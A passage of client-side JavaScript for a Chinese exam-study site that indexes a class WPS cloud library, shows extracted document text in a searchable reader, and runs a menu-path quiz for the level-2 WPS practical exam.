          '<div class="sitem"><b class="mono">' + escR(String(d.updated || "").slice(5).replace("-", ".")) +
          "</b><span>抓取日期</span></div>";
        box.innerHTML = (d.vendors || []).map(function (v) {
          return '<div class="vgroup" id="v-' + escR(v.key) + '">' +
            '<div class="vg-h"><b>' + escR(v.name) + '</b><span class="vg-tag">' + escR(v.kind) + "</span>" +
            '<small class="mono">' + v.ok + "/" + v.total + "</small></div>" +
            '<p class="vg-intro">' + escR(v.intro) + "</p>" +
            '<div class="vg-sites">' + (v.sites || []).map(vdSite).join("") + "</div>" +
            (v.todo ? '<div class="vg-todo">' + escR(v.todo) + "</div>" : "") + "</div>";
        }).join("");
      }).catch(function (e) {
        box.removeAttribute("data-done");
        box.innerHTML = '<div class="vnote">读取失败：' + escR(e && e.message || "未知") + "（刷新再试）</div>";
      });
  }
  window.__LD_OPEN_VENDORS = vdPaint;
  try {
    var _vh = (location.hash || "").replace(/^#/, "");
    if (_vh === "vendors" || (_vh === "" && window.__LD_ENTRY_MOD__ && window.__LD_ENTRY_MOD__.mod === "vendors")) vdPaint();
  } catch (e) {}

  (function initResources() {
    var chips = document.getElementById("rChips");
    if (!chips) return;
    xpackPaint();
    drivePaint();
    renderResources("all");
    chips.addEventListener("click", function (e) {
      var b = e.target.closest("button");
      if (!b) return;
      chips.querySelectorAll("button").forEach(function (x) { x.classList.remove("on"); });
      b.classList.add("on");
      renderResources(b.getAttribute("data-k"));
    });
  })();

  /* ===== WPS 班级云库资料层 ===== */
  var WPS = (DATA.wps && DATA.wps.items) ? DATA.wps.items : [];
  var WPS_ST = { q: "", kind: "all", topic: "all", show: 30, mode: "name" };
  var WPS_DOC = {};
  ((DATA.wpsText && DATA.wpsText.items) || []).forEach(function (r) { WPS_DOC[r.id] = r; });
  var WPS_ALL = null, WPS_ALL_LOADING = false;
  var WPS_ICO = { "文档": "DOC", "表格": "XLS", "演示": "PPT", "PDF": "PDF", "压缩包": "ZIP", "文本": "TXT", "视频": "VID", "其他": "FILE" };
  var WPS_OTHER = { "图片": 1, "文本": 1, "视频": 1, "演示": 1, "其他": 1 };

  function wpsKind(it) { return it.t === "dir" ? "目录" : (it.e || "其他"); }

  function wpsFilter() {
    var kws = WPS_ST.q.toLowerCase().split(/\s+/).filter(Boolean);
    return WPS.filter(function (it) {
      var k = wpsKind(it);
      if (WPS_ST.topic !== "all" && (it.topic || "其他资料") !== WPS_ST.topic) return false;
      if (WPS_ST.kind !== "all") {
        if (WPS_ST.kind === "其他") { if (!WPS_OTHER[k]) return false; }
        else if (k !== WPS_ST.kind) return false;
      }
      if (!kws.length) return true;
      var hay = (it.n + " " + it.p + " " + it.e).toLowerCase();
      for (var i = 0; i < kws.length; i++) if (hay.indexOf(kws[i]) < 0) return false;
      return true;
    });
  }

  /* ---- 正文阅读器：云端文件已抽成本地纯文本，点开就能读，不必回 WPS ---- */
  var docMask = null, docCache = {};

  /* 地址栏即书签：读到哪份、搜的什么、哪一套，都写回 URL，收藏/转发出去还能回到原地 */
  var LD_URL = {
    path: function () { return location.origin + location.pathname; },
    set: function (o) {
      var p = new URLSearchParams();
      if (o.doc) p.set("doc", o.doc);
      if (o.q) p.set("q", o.q);
      if (o.set) p.set("set", o.set);
      var s = p.toString(), h = location.hash || "";
      try { history.replaceState(null, "", (s ? "?" + s : location.pathname) + h); } catch (e) {}
    },
    copy: function (txt, btn) {
      if (!txt) return;
      var done = function () {
        if (!btn) return;
        var old = btn.getAttribute("data-t") || btn.textContent;
        btn.setAttribute("data-t", old);
        btn.textContent = "已复制";
        setTimeout(function () { btn.textContent = old; }, 1400);
      };
      try {
        navigator.clipboard.writeText(txt).then(done, function () { done(); });
      } catch (e) { done(); }
    }
  };
  window.__LD_URL = LD_URL;

  function ensureDocMask() {
    if (docMask) return docMask;
    var d = document.createElement("div");
    d.className = "docmask";
    d.innerHTML = '<div class="docbox" role="dialog" aria-modal="true">' +
      '<div class="dochead"><div class="docid"><b id="docTitle">正文</b><span id="docPath"></span></div>' +
      '<div class="docops"><input id="docFind" placeholder="页内搜关键词" autocomplete="off">' +
      '<span id="docHitN"></span><button id="docLink">复制链接</button><button id="docCopy">复制全文</button><button id="docClose">关闭</button></div></div>' +
      '<div class="docbody"><pre class="docpre" id="docBody"></pre></div></div>';
    document.body.appendChild(d);
    d.addEventListener("click", function (e) {
      if (e.target === d) closeDoc();
    });
    d.querySelector("#docClose").addEventListener("click", closeDoc);
    d.querySelector("#docLink").addEventListener("click", function () {
      var id = d.getAttribute("data-doc") || "";
      if (!id) return;
      var q = d.querySelector("#docFind").value.trim();
      LD_URL.copy(LD_URL.path() + "?doc=" + id + (q ? "&q=" + encodeURIComponent(q) : "") + "#wps", this);
    });
    d.querySelector("#docCopy").addEventListener("click", function () {
      var t = d.querySelector("#docBody").getAttribute("data-raw") || "";
      try {
        navigator.clipboard.writeText(t);
        this.textContent = "已复制";
        var b = this;
        setTimeout(function () { b.textContent = "复制全文"; }, 1400);
      } catch (err) {}
    });
    d.querySelector("#docFind").addEventListener("input", function () { paintDoc(this.value.trim()); });
    docMask = d;
    return d;
  }

  function closeDoc() { if (docMask) { docMask.classList.remove("on"); LD_URL.set({}); } }

  function paintDoc(q) {
    if (!docMask) return;
    var pre = docMask.querySelector("#docBody");
    var raw = pre.getAttribute("data-raw") || "";
    var hit = docMask.querySelector("#docHitN");
    if (!q) {
      pre.innerHTML = escR(raw);
      hit.textContent = "";
      return;
    }
    var low = raw.toLowerCase(), ql = q.toLowerCase(), i = 0, n = 0, out = "";
    while (true) {
      var p = low.indexOf(ql, i);
      if (p < 0) { out += escR(raw.slice(i)); break; }
      out += escR(raw.slice(i, p)) + "<mark>" + escR(raw.slice(p, p + q.length)) + "</mark>";
      i = p + q.length;
      n++;
      if (n > 400) { out += escR(raw.slice(i)); break; }
    }
    pre.innerHTML = out;
    hit.textContent = n ? n + " 处" : "没找到";
    var first = pre.querySelector("mark");
    if (first && first.scrollIntoView) first.scrollIntoView({ block: "center" });
  }

  function openDoc(id, q) {
    var meta = WPS_DOC[id] || {};
    var d = ensureDocMask();
    d.setAttribute("data-doc", id);
    LD_URL.set({ doc: id, q: (q || "").trim() });
    var pre = d.querySelector("#docBody");
    d.querySelector("#docTitle").textContent = meta.n || id;
    d.querySelector("#docPath").textContent = (meta.p || "") + (meta.chars ? " · " + meta.chars + " 字" : "");
    d.querySelector("#docFind").value = q || "";
    var local = WPS_ALL ? (WPS_ALL[id] && WPS_ALL[id].text) : null;
    if (local) {
      pre.setAttribute("data-raw", local);
      d.classList.add("on");
      paintDoc(q || "");
      return;
    }
    pre.textContent = "正在取正文…";
    pre.setAttribute("data-raw", "");
    d.classList.add("on");
    fetch("data/wps/" + id + ".json").then(function (r) { return r.json(); }).then(function (j) {
      var t = j.text || "";
      docCache[id] = t;
      pre.setAttribute("data-raw", t);
      paintDoc(q || "");
    }).catch(function () {
      pre.textContent = "取不到这份正文（构建时可能没抽出字，见索引里的说明）。";
    });
  }
  window.__LD_OPEN_DOC = openDoc;

  function ensureAll(cb) {
    if (WPS_ALL) return cb();
    if (WPS_ALL_LOADING) { setTimeout(function () { ensureAll(cb); }, 250); return; }
    WPS_ALL_LOADING = true;
    fetch("data/wps/all.json").then(function (r) { return r.json(); }).then(function (j) {
      WPS_ALL = j;
      WPS_ALL_LOADING = false;
      cb();
    }).catch(function () { WPS_ALL = {}; WPS_ALL_LOADING = false; cb(); });
  }

  function bodyHits(q) {
    var out = [], ql = q.toLowerCase();
    Object.keys(WPS_ALL || {}).forEach(function (id) {
      var rec = WPS_ALL[id] || {}, t = rec.text || "";
      var low = t.toLowerCase(), n = 0, i = 0, snips = [];
      while (n < 3) {
        var p = low.indexOf(ql, i);
        if (p < 0) break;
        snips.push(t.slice(Math.max(0, p - 55), Math.min(t.length, p + q.length + 75)).replace(/\s+/g, " "));
        i = p + ql.length;
        n++;
      }
      if (n) {
        var total = low.split(ql).length - 1;
        out.push({ id: id, n: rec.n || id, p: rec.p || "", total: total, snips: snips });
      }
    });
    out.sort(function (a, b) { return b.total - a.total; });
    return out;
  }

  function renderBodyHits(q) {
    var list = document.getElementById("wpsList");
    if (!list) return;
    var hits = bodyHits(q);
    var cnt = document.getElementById("wpsCount");
    if (!hits.length) {
      list.innerHTML = '<div class="rnone">' + Object.keys(WPS_DOC).length + " 份正文里没有这个关键词。</div>";
    } else {
      list.innerHTML = hits.slice(0, 40).map(function (h) {
        return '<div class="wps-row bodyhit"><div class="wps-ico">TXT</div>' +
          '<div class="wps-main"><div class="wps-name"><a href="javascript:;" data-doc="' + escR(h.id) + '" data-q="' + escR(q) + '">' +
          escR(h.n) + "</a><span class=\"bhit-n\">" + h.total + " 处</span></div>" +
          '<div class="wps-path">' + escR(h.p) + "</div>" +
          h.snips.map(function (s) { return '<div class="bhit-s">…' + escR(s) + "…</div>"; }).join("") +
          "</div></div>";
      }).join("");
    }
    if (cnt) cnt.textContent = "正文命中 " + hits.length + " 份文件" +
      (hits.length > 40 ? "，显示前 40 份" : "");
  }

  /* 上机练：菜单定位。题面与路径全部取自复习资料原文的「点击 … → …」，
     判分只判“这条要求走哪条路径”，不假装能验真机操作 */
  var W2D = { i: 0, list: [], ok: 0, bad: 0, wrong: {}, mode: "all", on: null };
  var W2D_KEY = "ld.wps2d.v1";

  function w2dLoad() {
    try {
      var j = JSON.parse(localStorage.getItem(W2D_KEY) || "{}");
      W2D.ok = j.ok || 0; W2D.bad = j.bad || 0;
      W2D.wrong = j.wrong || {}; W2D.mode = j.mode === "wrong" ? "wrong" : "all";
    } catch (e) {}
  }
  function w2dSave() {
    try {
      localStorage.setItem(W2D_KEY, JSON.stringify({ ok: W2D.ok, bad: W2D.bad, wrong: W2D.wrong, mode: W2D.mode }));
    } catch (e) {}
  }
  function w2dAll() { return (DATA.wps2 && DATA.wps2.steps && DATA.wps2.steps.items) || []; }
  function w2dBuild() {
    var all = w2dAll();
    W2D.list = W2D.mode === "wrong" ? all.filter(function (x) { return W2D.wrong[x.req]; }) : all.slice();
    if (W2D.i >= W2D.list.length) W2D.i = 0;
    W2D.on = null;
  }
  function w2dPaint() {
    var host = document.getElementById("w2Drill");
    if (!host) return;
    var box = host.querySelector(".w2d-body");
    if (!box) return;
    var S = DATA.wps2.steps || {};
    var n = W2D.list.length;
    host.querySelector(".pg").innerHTML = n
      ? "第 <b>" + (W2D.i + 1) + "</b>/" + n + " · 对 <b>" + W2D.ok + "</b> 错 <b>" + W2D.bad + "</b>" +
        (W2D.mode === "wrong" ? ' <i>（只练错题）</i>' : "")
      : "对 <b>" + W2D.ok + "</b> 错 <b>" + W2D.bad + "</b>";
    var mw = host.querySelector('[data-w2d="wrong"]');
    if (mw) mw.classList.toggle("on", W2D.mode === "wrong");
    if (!n) {
      box.innerHTML = '<div class="w2d-q">' +
        (W2D.mode === "wrong" ? "错题清空了。切回“全部”继续练。" : "这份练习还没有题目。") + "</div>";
      return;
    }
    var it = W2D.list[W2D.i];
    box.innerHTML = '<div class="w2d-q"><span class="k">Q' + (W2D.i + 1) + '</span>' +
      '做「<em>' + escR(it.req) + '</em>」这一步，从哪条菜单路径进？</div>' +
      '<div class="w2d-o">' + it.opts.map(function (o, k) {
        return '<button data-k="' + k + '">' + escR(o) + "</button>";
      }).join("") + "</div>" +
      '<div class="w2d-f"></div>';
    box.setAttribute("data-i", W2D.i);
  }
  function w2dAnswer(k) {
    var host = document.getElementById("w2Drill");
    if (!host) return;
    var it = W2D.list[W2D.i];
    if (!it || W2D.on) return;
    var right = k === it.ans;
    W2D.on = k;
    if (right) { W2D.ok++; delete W2D.wrong[it.req]; }
    else { W2D.bad++; W2D.wrong[it.req] = 1; }
    w2dSave();
    var btns = host.querySelectorAll(".w2d-o button");
    for (var i = 0; i < btns.length; i++) {
      var kk = parseInt(btns[i].getAttribute("data-k"), 10);
      btns[i].disabled = true;
      if (kk === it.ans) btns[i].classList.add("ok");
      else if (kk === k) btns[i].classList.add("bad");
    }
    var f = host.querySelector(".w2d-f");
    f.className = "w2d-f on";
    f.innerHTML = (right ? '<span class="ok">对了</span>' : '<span class="bad">不对</span>') +
      " · 原文路径 <b>" + escR(it.path.join(" → ")) + "</b>" +
      '<div style="color:var(--mute)">出自复习资料 · 第 ' + it.unit + " 单元「" + escR(it.unitName || "") + "」</div>" +
      '<div class="ops"><button data-w2d="doc">看原文这一步</button>' +
      '<button data-w2d="next">' + (W2D.i + 1 >= W2D.list.length ? "练完了，从头再来" : "下一题") + "</button></div>";
    var pg = host.querySelector(".pg");
    if (pg) pg.innerHTML = "第 <b>" + (W2D.i + 1) + "</b>/" + W2D.list.length +
      " · 对 <b>" + W2D.ok + "</b> 错 <b>" + W2D.bad + "</b>" +
      (W2D.mode === "wrong" ? ' <i>（只练错题）</i>' : "");
  }
  function w2dNext() {
    W2D.on = null;
    W2D.i = (W2D.i + 1) % Math.max(1, W2D.list.length);
    if (W2D.i === 0 && W2D.mode === "wrong") w2dBuild();
    w2dPaint();
  }
  function w2dInit() {
    var host = document.getElementById("w2Drill");
    if (!host) return;
    w2dLoad();
    w2dBuild();
    w2dPaint();
    host.addEventListener("click", function (e) {
      var b = e.target.closest("[data-k]");
      if (b && !b.disabled) { w2dAnswer(parseInt(b.getAttribute("data-k"), 10)); return; }
      var t = e.target.closest("[data-w2d]");
      if (!t) return;
      var act = t.getAttribute("data-w2d");
      if (act === "next") { w2dNext(); return; }
      if (act === "doc") {
        var it = W2D.list[W2D.i];
        if (!it) return;
        openDoc(DATA.wps2.steps.doc, (it.unitName || "").slice(0, 12));
        return;
      }
      if (act === "wrong") {
        W2D.mode = W2D.mode === "wrong" ? "all" : "wrong";
        W2D.i = 0; w2dSave(); w2dBuild(); w2dPaint(); return;
      }
      if (act === "reset") {
        W2D.ok = 0; W2D.bad = 0; W2D.wrong = {}; W2D.mode = "all"; W2D.i = 0;
        w2dSave(); w2dBuild(); w2dPaint(); return;
      }
    });
  }

  /* 资料覆盖台账：云库每一份文件都在这里有一条，能读的读，不能读的写明为什么 */
  var WCOV = { mode: "", show: 80 };

  function fmtSz(n) {
    n = n || 0;
    return n >= 1048576 ? (n / 1048576).toFixed(1) + " MB" : Math.max(1, Math.round(n / 1024)) + " KB";
  }

  function renderCoverList() {
    var host = document.getElementById("wpsCover");
    if (!host) return;
    var box = host.querySelector(".wcov-list");
    if (!box) return;
    var C = DATA.wpsCover;
    var rows = WCOV.mode === "empty" ? C.emptyList : (WCOV.mode === "read" ? (C.readList || []) : C.binaryList);
    if (!WCOV.mode) { box.hidden = true; box.innerHTML = ""; return; }
    box.hidden = false;
    if (!rows.length) {
      box.innerHTML = '<div class="r"><b>这一类全部覆盖，没有剩下的。</b></div>';
      return;
    }
    if (WCOV.mode === "read") {
      box.innerHTML = rows.slice(0, WCOV.show).map(function (r) {
        var cz = r.chars >= 10000 ? (r.chars / 10000).toFixed(1) + " 万字" : r.chars + " 字";
        return '<div class="r" data-doc="' + escR(r.id) + '" style="cursor:pointer">' +
          '<i>' + escR((r.e || "?").toUpperCase()) + "</i>" +
          '<b title="' + escR(r.n) + '">' + escR(r.n) + "</b>" +
          '<em title="' + escR(r.p) + '">' + escR(r.p) + "</em>" +
          '<em style="max-width:20%">' + cz + " · 点开读</em></div>";
      }).join("") + (rows.length > WCOV.show
        ? '<div class="r"><b>还有 ' + (rows.length - WCOV.show) + " 条没展开。</b></div>" : "");
    } else {
      box.innerHTML = rows.slice(0, WCOV.show).map(function (r) {
        var right = WCOV.mode === "empty" ? escR(r.why || "") : "非文本 · " + escR(r.kind || "") + " · " + fmtSz(r.sz);
        return '<div class="r"><i>' + escR((r.e || "?").toUpperCase()) + "</i>" +
          '<b title="' + escR(r.n) + '">' + escR(r.n) + "</b>" +
          '<em title="' + escR(r.p) + '">' + escR(r.p) + "</em>" +
          '<em style="max-width:26%">' + right + "</em></div>";
      }).join("") + (rows.length > WCOV.show
        ? '<div class="r"><b>还有 ' + (rows.length - WCOV.show) + " 条没展开。</b></div>" : "");
    }
    var more = host.querySelector('[data-wcov="more"]');
    if (more) {
      more.hidden = rows.length <= WCOV.show;
      more.textContent = "再看 80 条（剩 " + Math.max(0, rows.length - WCOV.show) + "）";
    }
  }

  function renderCover() {
    var host = document.getElementById("wpsCover");
    if (!host || !DATA.wpsCover) return;
    var C = DATA.wpsCover, s = C.stats;
    var h = '<div class="wcov-h">云库核账 · 每一份都在账上 <span>文件 ' + s.files + " · 目录 " + s.dirs + "</span></div>" +
      '<div class="wcov-n">' + escR(C.note) + "</div>" +
      '<div class="wcov-kpi">' +
      "<div><b>" + s.files + "</b><span>云库文件</span></div>" +
      '<div class="good"><b>' + s.textOk + "</b><span>站内可读正文</span></div>" +
      '<div class="' + (s.textEmpty ? "warn" : "") + '"><b>' + s.textEmpty + "</b><span>待补 / 抽不出</span></div>" +
      "<div><b>" + s.binary + "</b><span>非文本（无字可抽）</span></div>" +
      "<div><b>" + (s.chars / 10000).toFixed(0) + "万</b><span>正文总字数</span></div>" +
      "</div>";
    if (C.cert31 && C.cert31.total) {
      var c31 = C.cert31;
      h += '<div class="wcov-sub">3+1 · 华为三门微认证 + 升级考：<b>' + c31.total + "</b> 份资料，站内可读 <b>" +
        c31.ok + "</b> 份 · 共 " + (c31.chars / 10000).toFixed(1) + " 万字（点条目直接读正文，虚线的是没文字层的工具包）</div>" +
        '<div class="wcov-cert">' + c31.items.map(function (x) {
          var cz = x.ok ? (x.chars >= 10000 ? (x.chars / 10000).toFixed(1) + " 万字" : x.chars + " 字") : "无文字层";
          return '<div class="c' + (x.ok ? "" : " miss") + '"' + (x.ok ? ' data-doc="' + escR(x.id) + '"' : "") +
            ' title="' + escR(x.n) + '"><i>' + escR((x.e || "?").toUpperCase()) + "</i><span>" +
            escR(x.n.length > 34 ? x.n.slice(0, 33) + "…" : x.n) + "</span><em>" + cz + "</em></div>";
        }).join("") + "</div>";
    }
    h += '<table class="wcov-tb"><tr><th>主题</th><th>文本类</th><th>可读</th><th>非文本</th><th>字数</th></tr>' +
      C.byTopic.map(function (t) {
        return "<tr><td>" + escR(t.topic) + "</td><td>" + t.text + "</td><td><b>" + t.ok + "</b></td><td>" +
          t.bin + "</td><td>" + (t.chars >= 10000 ? Math.round(t.chars / 10000) + "万" : t.chars) + "</td></tr>";
      }).join("") +
      '<tr class="tot"><td>合计</td><td>' + s.textFiles + "</td><td>" + s.textOk + "</td><td>" + s.binary +
      "</td><td>" + (s.chars / 10000).toFixed(1) + "万</td></tr></table>";
    h += '<div class="wcov-ops"><button data-wcov="read">站内可读 ' + s.textOk + " 份</button>" +
      '<button data-wcov="empty">待补 / 抽不出 ' + s.textEmpty + " 份</button>" +
      '<button data-wcov="binary">非文本 ' + s.binary + " 份（" + fmtSz(s.binaryBytes) + "）</button>" +
      '<button data-wcov="more" hidden>再看</button></div>' +
      '<div class="wcov-list" hidden></div>';
    if (C.outside && C.outside.length) {
      h += C.outside.map(function (o) {
        return '<div class="wcov-n" style="margin-top:10px;border-top:1px dashed var(--line);padding-top:8px">' +
          "范围外还有一片：<b>" + escR(o.name) + "</b> —— 文件 " + o.files + " 份（其中文本类 " + o.textFiles +
          " 份 / " + fmtSz(o.textBytes) + "，全部 " + fmtSz(o.bytes) + "），目录 " + o.dirs +
          " 个。" + escR(o.note) + "</div>";
      }).join("");
    }
    host.innerHTML = h;
    WCOV.mode = ""; WCOV.show = 80;
    host.addEventListener("click", function (e) {
      var row = e.target.closest("[data-doc]");
      if (row) { openDoc(row.getAttribute("data-doc"), ""); return; }
      var b = e.target.closest("[data-wcov]");
      if (!b) return;
      var a = b.getAttribute("data-wcov");
      if (a === "more") { WCOV.show += 80; renderCoverList(); return; }
      WCOV.mode = WCOV.mode === a ? "" : a;
      WCOV.show = 80;
      host.querySelectorAll("[data-wcov]").forEach(function (x) {
        if (x.getAttribute("data-wcov") !== "more") x.classList.toggle("on", x.getAttribute("data-wcov") === WCOV.mode);
      });
      renderCoverList();
    });
  }

  function renderWps2() {
    var host = document.getElementById("wps2");
    if (!host || !DATA.wps2) return;
    var C = DATA.wps2, sets = C.sets || [], extra = C.extra || [];
    var read = 0, all = 0;
    sets.forEach(function (s) {
      (s.files || []).forEach(function (f) {
        all++;
        var d = WPS_DOC[f.id];
        if (d && d.ok) read++;
      });
    });
    function docBtn(id, label) {
      var d = WPS_DOC[id];
      if (d && d.ok) return '<button data-doc="' + escR(id) + '">' + (label || "读全文") + "</button>";
      return '<span class="noread" title="这份抽不出文字（扫描件或纯图片）">无正文</span>';
    }
    function cloudA(id, label) {
      return '<a href="' + escR(C.root.replace(/545141162822$/, id)) + '" target="_blank" rel="noopener noreferrer">' + escR(label) + " ↗</a>";
    }
    var h = '<div class="wps2-h"><h3>计算机二级 WPS · 上机 16 套</h3>' +
      '<span class="tag">二级</span>' +
      '<span class="meta">' + sets.length + " 套 · 参考答案 " + all + " 份 · 站内可读 " + read + " 份</span></div>" +
      '<p class="wps2-note">' + escR(C.note) + "</p>";
    h += '<div class="wps2-x">' + extra.map(function (f) {
      var d = WPS_DOC[f.id];
      return '<div class="w2row"><span class="nm" title="' + escR(f.n) + '">' + escR(f.n) + "</span>" +
        (d && d.ok ? '<button data-doc="' + escR(f.id) + '">' + (d.chars >= 1000 ? Math.round(d.chars / 1000) + "k字" : d.chars + "字") + "</button>" : docBtn(f.id)) +
        "</div>";
    }).join("") + "</div>";
    var U = C.units;
    if (U && U.units && U.units.length) {
      h += '<div class="w2unit"><div class="w2unit-h">考点手册按单元读 <span>' + U.total + " 字 · " +
        U.units.length + ' 节</span></div><div class="w2unit-x">' +
        U.units.map(function (u) {
          return '<button data-doc="' + escR(U.doc) + '" data-q="' + escR(u.title.slice(0, 12)) + '">' +
            escR(u.title) + "</button>";
        }).join("") + "</div></div>";
    }
    var ST2 = C.steps;
    if (ST2 && ST2.items && ST2.items.length) {
      h += '<div class="w2drill" id="w2Drill"><div class="w2drill-h">上机练 · 菜单定位 ' +
        '<span>' + ST2.items.length + " 题 · 来自复习资料原文路径</span></div>" +
        '<div class="w2drill-n">' + escR(ST2.note) + "</div>" +
        '<div class="w2d-top"><span class="pg"></span>' +
        '<button data-w2d="wrong">只练错题</button><button data-w2d="reset">重置成绩</button></div>' +
        '<div class="w2d-body"></div></div>';
    }
    h += '<div class="wps2-grid">' + sets.map(function (s) {
      var rows = (s.files || []).map(function (f) {
        var ext = (f.n.split(".").pop() || "").toLowerCase();
        var ico = ext === "xlsx" ? "XLS" : ext === "pdf" ? "PDF" : ext === "pptx" || ext === "ppsx" ? "PPT" : "DOC";
        return '<div class="f"><i>' + ico + "</i><span title=\"" + escR(f.n) + "\">" + escR(f.n) + "</span>" + docBtn(f.id) + "</div>";
      }).join("");
      return '<div class="w2set"><div class="no">SET ' + String(s.no).padStart(2, "0") + "</div>" +
        '<div class="ttl">第 ' + s.no + " 套</div>" + rows +
        '<div class="dirs">' + cloudA(s.raw, "原始素材") + cloudA(s.work, "作答文件") + cloudA(s.ans, "参考答案夹") +
        '<button class="w2cp" data-copyset="' + s.no + '">复制本套链接</button></div></div>';
    }).join("") + "</div>";
    host.innerHTML = h;
    w2dInit();
    host.addEventListener("click", function (e) {
      var cp = e.target.closest("[data-copyset]");
      if (cp) {
        e.preventDefault();
        var no = cp.getAttribute("data-copyset");
        var url = LD_URL.path() + "?set=" + no + "#wps2";
        LD_URL.copy(url, cp);
        LD_URL.set({ set: no });
        gotoSet(no);
        return;
      }
      var b = e.target.closest("[data-doc]");
      if (!b) return;
      e.preventDefault();
      openDoc(b.getAttribute("data-doc"), b.getAttribute("data-q") || "");
    });
  }

  /* 把某一套滚到眼前并闪一下，配合 ?set=N 的书签 */
  function gotoSet(no) {
    var host = document.getElementById("wps2");
    if (!host) return;
    var cards = host.querySelectorAll(".w2set");
    for (var i = 0; i < cards.length; i++) {
      var head = cards[i].querySelector(".no");
      if (head && parseInt(head.textContent.replace(/\D/g, ""), 10) === parseInt(no, 10)) {
        if (cards[i].scrollIntoView) cards[i].scrollIntoView({ block: "center" });
        cards[i].classList.add("hl");
        setTimeout(function () { cards[i].classList.remove("hl"); }, 2600);
        return;
      }
    }
  }
  window.__LD_GOTO_SET = gotoSet;
  window.__LD_REC = renderMyRec;

  function renderWpsSum() {
    var host = document.getElementById("wpsSum");
    if (!host || !DATA.wps) return;
    var s = DATA.wps.stats || {};
    host.innerHTML =
      '<div class="wps-kpi"><span>目录</span><b>' + (s.dirs || 0) + "</b></div>" +
      '<div class="wps-kpi"><span>文件</span><b>' + (s.files || 0) + "</b></div>" +
      '<div class="wps-kpi"><span>文档</span><b>' + ((s.byExt || {})["文档"] || 0) + "</b></div>" +
      '<div class="wps-kpi"><span>表格</span><b>' + ((s.byExt || {})["表格"] || 0) + "</b></div>" +
      '<div class="wps-kpi"><span>PDF</span><b>' + ((s.byExt || {})["PDF"] || 0) + "</b></div>" +
      '<div class="wps-kpi"><span>压缩包</span><b>' + ((s.byExt || {})["压缩包"] || 0) + "</b></div>" +
      '<div class="wps-kpi"><span>最深</span><b>' + (s.depth || 0) + "</b></div>";
  }

  function renderWps() {
    var list = document.getElementById("wpsList");
    if (!list) return;
    var hits = wpsFilter();
    var kws = WPS_ST.q.toLowerCase().split(/\s+/).filter(Boolean);
    var show = hits.slice(0, WPS_ST.show);
    if (!hits.length) {
      list.innerHTML = '<div class="rnone">没有匹配的条目。换个词，或点“全部”。</div>';
    } else {
      list.innerHTML = show.map(function (it) {
        var k = wpsKind(it);
        var ico = it.t === "dir" ? "DIR" : (WPS_ICO[k] || "FILE");
        var path = it.p || "班级云库";
        var doc = WPS_DOC[it.id];
        return '<div class="wps-row">' +
          '<div class="wps-ico' + (it.t === "dir" ? " dir" : "") + '">' + escR(ico) + "</div>" +
          '<div class="wps-main"><div class="wps-name">' + hl(it.n, kws) +
          (doc && doc.ok ? '<span class="wps-read">可读 ' + (doc.chars >= 1000 ? Math.round(doc.chars / 1000) + "k" : doc.chars) + " 字</span>" : "") + "</div>" +
          '<div class="wps-path">' + escR(path) + " · " + escR(k) + (it.d ? " · L" + it.d : "") + (it.topic ? ' · <b class="wps-topic">' + escR(it.topic) + "</b>" : "") + "</div></div>" +
          (doc && doc.ok ? '<button class="wps-act doc" data-doc="' + escR(it.id) + '">读全文</button>' : "") +
          (it.u ? '<a class="wps-act" href="' + escR(it.u) + '" target="_blank" rel="noopener noreferrer">去云库 ↗</a>' : "") +
          "</div>";
      }).join("");
    }
    var cnt = document.getElementById("wpsCount");
    if (cnt) cnt.textContent = "命中 " + hits.length + " / " + WPS.length + " 条" +
      (hits.length > show.length ? "，已显示 " + show.length + " 条" : "");
    var more = document.getElementById("wpsMore");
    if (more) {
      more.hidden = hits.length <= WPS_ST.show;
      more.textContent = "再看 30 条（还剩 " + Math.max(0, hits.length - WPS_ST.show) + "）";
    }
  }

  (function initWps() {
    var host = document.getElementById("wpsList");
    if (!host) return;
    renderWps2();
    renderCover();
    renderWpsSum();
    renderWps();
    if (DATA.wps && DATA.wps.stats) {
      var nEl = document.getElementById("wpsN");
      if (nEl) nEl.textContent = DATA.wps.stats.total;
      var bEl = document.getElementById("wpsBrief");
      if (bEl) bEl.textContent = "目录 " + DATA.wps.stats.dirs + " · 文件 " + DATA.wps.stats.files;
    }
    var root = document.getElementById("wpsRoot");
    if (root && DATA.wps && DATA.wps.root) root.href = DATA.wps.root;
    var tops = document.getElementById("wpsTopics");
    if (tops && DATA.wps && DATA.wps.stats && DATA.wps.stats.topics) {
      var tp = DATA.wps.stats.topics;
      var th = '<button class="on" data-topic="all">不分主题</button>';
      Object.keys(tp).forEach(function (k) {
        th += '<button data-topic="' + escR(k) + '">' + escR(k) + ' <span class="nnum">' + tp[k] + "</span></button>";
      });
      tops.innerHTML = th;
      tops.addEventListener("click", function (e) {
        var b = e.target.closest("button");
        if (!b) return;
        tops.querySelectorAll("button").forEach(function (x) { x.classList.remove("on"); });
        b.classList.add("on");
        WPS_ST.topic = b.getAttribute("data-topic");
        WPS_ST.show = 30;
        renderWps();
      });
    }
    var q = document.getElementById("wpsQ");
    if (q) {
      var bar = document.createElement("div");
      bar.className = "wps-mode";
      bar.innerHTML = '<button data-mode="name" class="on">搜文件名</button>' +
        '<button data-mode="body">搜正文（' + Object.keys(WPS_DOC).length + ' 份，已抽成本地文本）</button>';
      q.parentNode.insertBefore(bar, q.nextSibling);
      bar.addEventListener("click", function (e) {
        var b = e.target.closest("button");
        if (!b) return;
        bar.querySelectorAll("button").forEach(function (x) { x.classList.remove("on"); });
        b.classList.add("on");
        WPS_ST.mode = b.getAttribute("data-mode");
        if (WPS_ST.mode === "body") {
          ensureAll(function () {
            if (WPS_ST.q.length >= 2) renderBodyHits(WPS_ST.q);
            else {
              var list = document.getElementById("wpsList");
              if (list) list.innerHTML = '<div class="rnone">输入两个字以上，在 ' + Object.keys(WPS_DOC).length + " 份正文里搜。</div>";
            }
          });
        } else renderWps();
      });
      q.addEventListener("input", function () {
        WPS_ST.q = q.value.trim();
        WPS_ST.show = 30;
        if (WPS_ST.mode === "body") {
          if (WPS_ST.q.length >= 2) ensureAll(function () { renderBodyHits(WPS_ST.q); });
          else renderWps();
        } else renderWps();
      });
    }
    var wl = document.getElementById("wpsList");
    if (wl) wl.addEventListener("click", function (e) {
      var b = e.target.closest("[data-doc]");
      if (!b) return;
      e.preventDefault();
      openDoc(b.getAttribute("data-doc"), b.getAttribute("data-q") || "");
    });
    var chips = document.getElementById("wpsChips");
    if (chips) chips.addEventListener("click", function (e) {
      var b = e.target.closest("button");
      if (!b) return;
      chips.querySelectorAll("button").forEach(function (x) { x.classList.remove("on"); });
      b.classList.add("on");
      WPS_ST.kind = b.getAttribute("data-k");
      WPS_ST.show = 30;
      renderWps();
    });
